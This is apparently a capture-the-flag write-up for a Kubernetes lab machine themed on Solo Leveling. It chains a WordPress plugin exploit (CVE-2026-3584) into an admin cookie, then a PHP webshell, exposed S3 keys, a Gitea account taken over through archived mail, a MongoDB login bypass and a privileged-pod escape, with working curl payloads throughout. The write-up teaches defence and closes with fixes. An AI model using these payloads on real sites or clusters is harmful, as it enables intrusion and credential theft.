# Ahjin Guild

## Overview

**Ahjin Guild** is a medium-difficulty Kubernetes boot2root machine built for BSides Algiers 2026. The theme is *Solo Leveling*: the player steps into the infrastructure of a fictional S-rank Hunter guild, where a single-node k3s cluster hosts a public WordPress site, a corporate Gitea instance, an internal mail server, and a monitoring dashboard called **KubeWatch**.

The goal is a single flag at `/root/flag.txt` on the cluster node. Getting there requires chaining six different classes of mistake, from an unauthenticated WordPress plugin bug to a privileged container mounting the host disk.

![Ahjin Guild recruitment site](./public/writeups/ahjin-guild/images/01-wordpress-site.png)

## Design Intent

This machine was built as a guided tour of cloud-native attack surfaces. Instead of putting one big vulnerability behind a login screen, each step introduces a different bug class and naturally leads into the next one:

- **Entry point — CVE-2026-3584 in Kali Forms 2.4.9**: an unauthenticated attacker can overwrite an internal placeholder callable and ask WordPress to execute `wp_set_auth_cookie(1)`, becoming the administrator without knowing a password.
- **Secret discovery, not password reuse**: the WordPress backup configuration exposes S3 credentials in the pod environment. The key belongs to the guild's backup bucket, but the Garage policy is too broad and also allows reading the `mail-archive` bucket.
- **Business-logic flaw**: the mail server archives every message. Gitea only accepts `@ahjin.corp` addresses and requires confirmation, so the player must learn the real employee address (`hunter_sung@ahjin.corp`) from the archived mail, register with it, and recover the activation link from the archive.
- **Source review over guessing**: KubeWatch's login passes raw JSON straight into MongoDB. On its own, a NoSQL injection only gives the Stats page — the admin diagnostic console has no link in the UI and lives at `/cr4zy-d3bug1ng`. That route is only revealed by reading the internal `ahjin/kubewatch` repository in Gitea.
- **Container escape**: KubeWatch runs with `privileged: true`, so its admin debug console can mount the node's root disk and read the flag. To stop shortcuts, service-account tokens are disabled on the other pods and NetworkPolicies keep the WordPress pod away from KubeWatch and MongoDB.

Because the machine was also used in a shared event, mailbox contents, archived messages, and Gitea accounts are wiped every 15 minutes. That keeps the email step fair when several players are working at the same time.

| Component | Namespace | Purpose |
|-----------|-----------|---------|
| WordPress + MariaDB | `corp` | Public guild site and entry point |
| Garage S3 | `corp` | WordPress backups and the mail archive |
| Postfix / archive job | `corp` | Archives every mail into S3 every minute |
| Gitea | `corp` | Internal source code, e.g. `ahjin/kubewatch` |
| KubeWatch + MongoDB | `infra` | Cluster dashboard with a privileged admin debug console |

## 1. Recon

The target exposes SSH and HTTP. Traefik routes three hostnames on port 80: `www.ahjin.corp`, `git.ahjin.corp`, and `monitor.ahjin.corp`. The names show up in the site content, archived mail, and Gitea source, so add them to `/etc/hosts`:

```bash
echo "10.10.20.20 www.ahjin.corp git.ahjin.corp monitor.ahjin.corp" | sudo tee -a /etc/hosts
nmap -sT -Pn -p 22,80,443 10.10.20.20
```

![Nmap and contact page nonce](./public/writeups/ahjin-guild/images/10-terminal-nmap.png)

Browsing `http://www.ahjin.corp/` shows a small corporate WordPress site. The **Contact** page embeds a Kali Forms form, and the page source contains the AJAX nonce used by the plugin.

![Contact page with Kali Forms](./public/writeups/ahjin-guild/images/02-wordpress-contact.png)

## 2. Foothold: Kali Forms 2.4.9 (CVE-2026-3584)

The installed Kali Forms version is **2.4.9** (visible in the plugin readme and in the admin panel once logged in). The vulnerable `kaliforms_form_process` AJAX handler accepts POSTed `data[...]` fields and turns them into placeholders. One of the placeholders, `{entryCounter}`, is later invoked with:

```php
call_user_func($placeholdered_data['{entryCounter}'], $this->post->ID);
```

By setting `data[entryCounter]=wp_set_auth_cookie` and choosing `data[formId]=1` (an existing post owned by the administrator), the handler calls `wp_set_auth_cookie(1)`. The response sets a valid WordPress login cookie for user ID 1.

```bash
NONCE=$(curl -s -H 'Host: www.ahjin.corp' http://10.10.20.20/contact/ \
  | grep -oE '"ajax_nonce":"[a-f0-9]+"' | head -1 | cut -d'"' -f4)

curl -s -c wp.jar -H 'Host: www.ahjin.corp' \
  http://10.10.20.20/wp-admin/admin-ajax.php \
  --data-urlencode 'action=kaliforms_form_process' \
  --data-urlencode "data[nonce]=$NONCE" \
  --data-urlencode 'data[formId]=1' \
  --data-urlencode 'data[entryCounter]=wp_set_auth_cookie'

grep -c wordpress_logged_in wp.jar   # 1
```

With the administrator cookie, upload a tiny plugin containing a PHP command shell through **Plugins → Add Plugin → Upload Plugin** (the capture shows it installed as `Guild Diagnostics`). The plugin uploader is an intended WordPress admin feature, so the attacker only needs a zip with a one-line plugin header and a `system($_REQUEST['c'])` call.

![WordPress admin plugins page](./public/writeups/ahjin-guild/images/03-wordpress-admin-plugins.png)

Calling the uploaded plugin returns a shell as `www-data` inside the WordPress pod:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![Authenticated WordPress and webshell RCE](./public/writeups/ahjin-guild/images/11-terminal-cve-rce.png)

## 3. S3 Keys and the Mail Archive

The WordPress pod is configured with backup credentials for Garage, the S3-compatible storage running in the cluster. They are readable from the environment of the pod:

```bash
w() { curl -s -H 'Host: www.ahjin.corp' \
  "http://10.10.20.20/wp-content/plugins/<shell>/<shell>.php" \
  --data-urlencode "c=$1"; }

w 'env | grep ^AHJIN_BACKUP_S3_'
```

```text
AHJIN_BACKUP_S3_BUCKET=ahjin-backups
AHJIN_BACKUP_S3_REGION=garage
AHJIN_BACKUP_S3_ENDPOINT=http://storage.corp.svc.cluster.local:3900
AHJIN_BACKUP_S3_KEY=GK3568a8f42c068d9a2c454271
AHJIN_BACKUP_S3_SECRET=97bae7...
```

The MinIO client `mc` is preinstalled in the WordPress image, which makes interacting with Garage straightforward from the webshell:

```bash
w 'mc alias set bk $AHJIN_BACKUP_S3_ENDPOINT $AHJIN_BACKUP_S3_KEY $AHJIN_BACKUP_S3_SECRET >/dev/null; mc ls bk'
```

```text
[2026-12-23 15:06:37 UTC]     0B mail-archive/
[2026-12-23 15:06:36 UTC]     0B ahjin-backups/
```

The backup key can see two buckets: its own `ahjin-backups` and **`mail-archive`**. That second permission is the over-privileged part: the key was meant for WordPress backups only.

![S3 credentials and buckets](./public/writeups/ahjin-guild/images/12-terminal-s3-keys.png)

Listing the archive shows old and live mail:

```bash
w 'mc ls -r bk/mail-archive'
w 'mc cat bk/mail-archive/old/2026-11-02-welcome.eml'
```

The welcome message reveals that `hunter_sung@ahjin.corp` is the only real mailbox on the server and that **everything going through the mail server is archived**. The `live/` directory receives a copy of every new message within about a minute.

![Reading the archived welcome mail](./public/writeups/ahjin-guild/images/13-terminal-s3-mail.png)

## 4. Gitea Account via the Archived Confirmation Mail

`git.ahjin.corp` is a Gitea instance restricted to corporate addresses: sign-ups require an `@ahjin.corp` email, and the account stays inactive until the confirmation link is opened.

Because mail is archived, registering with `hunter_sung@ahjin.corp` lets us read the confirmation message straight from S3:

1. Register a new Gitea user with email `hunter_sung@ahjin.corp`.
2. Wait up to a minute for the archiver to mirror the message into `mail-archive/live/<date>/`.
3. Read the new `.eml` and find `/user/activate?code=...`.
4. Open the activation URL and set the password to activate the account.

```bash
w 'mc ls -r bk/mail-archive/live'
w 'mc cat bk/mail-archive/live/2026-12-23/210100-1798057235.V801I24c16M307538.eml' \
  | grep -E '^(Subject|From|To):|^Hi|^http://git'
```

```text
Subject: Please activate your account
From: "Ahjin Git" <git@ahjin.corp>
To: "guildhunter" <hunter_sung@ahjin.corp>
Hi *guildhunter*, thanks for registering at Gitea!
http://git.ahjin.corp/user/activate?code=...
```

![Reading the Gitea activation email from S3](./public/writeups/ahjin-guild/images/14-terminal-gitea-mail.png)

Once logged in, the internal repository `ahjin/kubewatch` is visible. It is a small Flask application with a Stats dashboard and a source-level secret: a `POST /api/login` handler that passes user input straight into MongoDB and a hidden admin route.

![KubeWatch repository](./public/writeups/ahjin-guild/images/04-gitea-source-top.png)

![KubeWatch login source — raw MongoDB query](./public/writeups/ahjin-guild/images/05-gitea-source-nosqli.png)

```python
@app.post("/api/login")
def api_login():
    data = request.get_json(silent=True) or {}
    user = db.users.find_one({"username": data.get("username"),
                             "password": data.get("password")})
```

Because `data.get("password")` is inserted as-is, sending a Mongo query operator instead of a string bypasses the password check:

```json
{"username": "admin", "password": {"$ne": ""}}
```

Further down in `app.py` is the route that is not linked anywhere in the UI:

![KubeWatch hidden debug route](./public/writeups/ahjin-guild/images/06-gitea-source-debug-route.png)

```python
@app.route("/cr4zy-d3bug1ng", methods=["GET", "POST"])
def debug():
    if not logged_in():
        return redirect(url_for("login"))
    if session.get("role") != "admin":
        return render_template("locked.html"), 403
```

The route requires an admin session and runs shell commands inside the KubeWatch pod. The deployment manifest shows that the pod runs with `privileged: true`.

## 5. NoSQL Injection and the Hidden Debug Console

The public login form is at `monitor.ahjin.corp`:

![KubeWatch login page](./public/writeups/ahjin-guild/images/07-kubewatch-login.png)

Authenticate with the Mongo operator injection:

```bash
curl -s -c kw.jar -H 'Host: monitor.ahjin.corp' \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$ne":""}}' \
  http://10.10.20.20/api/login
```

```json
{"ok":true,"role":"admin","user":"admin"}
```

The normal Stats page only shows nodes and pods — useful confirmation, but not the flag:

![KubeWatch stats page](./public/writeups/ahjin-guild/images/08-kubewatch-stats.png)

The route from the Gitea source gives root code execution inside the privileged KubeWatch pod:

```bash
curl -s -b kw.jar -H 'Host: monitor.ahjin.corp' --data-urlencode 'cmd=id' \
  http://10.10.20.20/cr4zy-d3bug1ng | grep -oE 'uid=.*root\)'
# uid=0(root) gid=0(root) groups=0(root)
```

## 6. Container Escape to the Node

Inside the privileged pod, the host disk is visible under `/dev`. Find the node's root partition with `lsblk` (the screenshot uses `/dev/sda1`, the partition layout on the deployed node), mount it, and read the flag:

```bash
curl -s -b kw.jar -H 'Host: monitor.ahjin.corp' \
  --data-urlencode 'cmd=mount /dev/sda1 /mnt; cat /mnt/root/flag.txt; umount /mnt' \
  http://10.10.20.20/cr4zy-d3bug1ng | grep -oE 'shellmates\{[^}]+\}'
```

![Root in the privileged pod and the flag](./public/writeups/ahjin-guild/images/09-kubewatch-debug.png)

```text
shellmates{kumb3rn4t13s_w4s_n3v3r_fun_t0_pl4y_w1th_fr0m_th3_st4rt}
```

## What This Machine Teaches

| Stage | Vulnerability / mistake | Fix |
|-------|-------------------------|-----|
| WordPress → admin | Kali Forms 2.4.9 placeholder callable injection (CVE-2026-3584) | Update the plugin; never let user input choose a callable |
| Admin → S3 | Backup S3 credentials over-privileged for `mail-archive` | Scope the key to `ahjin-backups/*` only |
| S3 → Gitea | Archive exposed to a backup principal; email-only activation | Isolate mail storage and least-privilege storage policies |
| Gitea → KubeWatch | NoSQL operator injection in login | Validate/cast JSON types; use parameterized auth |
| KubeWatch → root | Hidden debug route exists only in source; admin feature executes shell commands | Do not ship a command console; remove privileged mode |
| Pod → host | `privileged: true` allows mounting the host disk | Drop privileges, restrict device access, enforce Pod Security |

The chain works because each layer trusts the previous one a little too much: a web vulnerability leaks storage credentials, storage reveals a corporate mail flow, the mail flow unlocks source code, and the source code reveals the route to a privileged pod.
